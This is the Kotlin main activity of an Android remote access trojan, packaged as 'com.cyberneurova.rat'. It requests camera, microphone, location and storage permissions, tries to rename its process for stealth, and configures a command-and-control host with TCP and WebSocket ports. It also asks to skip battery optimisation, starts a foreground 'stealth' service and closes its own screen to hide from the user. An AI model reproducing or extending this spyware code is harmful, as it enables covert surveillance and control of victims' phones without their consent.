package com.cyberneurova.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import androidx.appcompat.app.AppCompatActivity
import com.cyberneurova.rat.core.ConfigManager
import com.cyberneurova.rat.services.StealthForegroundService
import com.cyberneurova.rat.utils.ProcessHider

class MainActivity : AppCompatActivity() {

    companion object {
        private const val PERMISSION_REQUEST_CODE = 1001
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // Initialize Config
        ConfigManager.init(applicationContext)

        // Attempt Stealth Process Rename
        ProcessHider.attemptProcessRename()

        // Check and Request Permissions
        checkAndRequestPermissions()

        // If already configured and active, start service immediately
        if (ConfigManager.isActive()) {
            startStealthService()
        }
    }

    private fun checkAndRequestPermissions() {
        val permissions = mutableListOf(
            Manifest.permission.INTERNET,
            Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE
        )

        // Add runtime permissions for Android 6.0+
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            permissions.add(Manifest.permission.POST_NOTIFICATIONS)
        }

        val missingPermissions = permissions.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }

        if (missingPermissions.isNotEmpty()) {
            requestPermissions(missingPermissions.toTypedArray(), PERMISSION_REQUEST_CODE)
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERMISSION_REQUEST_CODE) {
            // If critical permissions granted, prompt to activate
            if (grantResults.any { it == PackageManager.PERMISSION_GRANTED }) {
                activateRat()
            }
        }
    }

    private fun activateRat() {
        // Set default C2 config if not set (for demo purposes)
        if (ConfigManager.getC2Host() == "192.168.0.102") {
            // In real scenario, you'd get this from a QR code or deep link
            ConfigManager.setC2Host("192.168.0.102") 
            ConfigManager.setTcpPort(8080)
            ConfigManager.setWsPort(8081)
        }

        // Request Battery Optimization Exclusion
        requestBatteryOptimization()

        // Mark as Active
        ConfigManager.setActive(true)

        // Start the Foreground Service
        startStealthService()

        // Finish Activity to hide UI
        finish()
    }

    private fun startStealthService() {
        val intent = Intent(this, StealthForegroundService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }

    private fun requestBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val powerManager = getSystemService(POWER_SERVICE) as android.os.PowerManager
            if (!powerManager.isIgnoringBatteryOptimizations(packageName)) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                intent.data = Uri.parse("package:$packageName")
                startActivity(intent)
            }
        }
    }
}
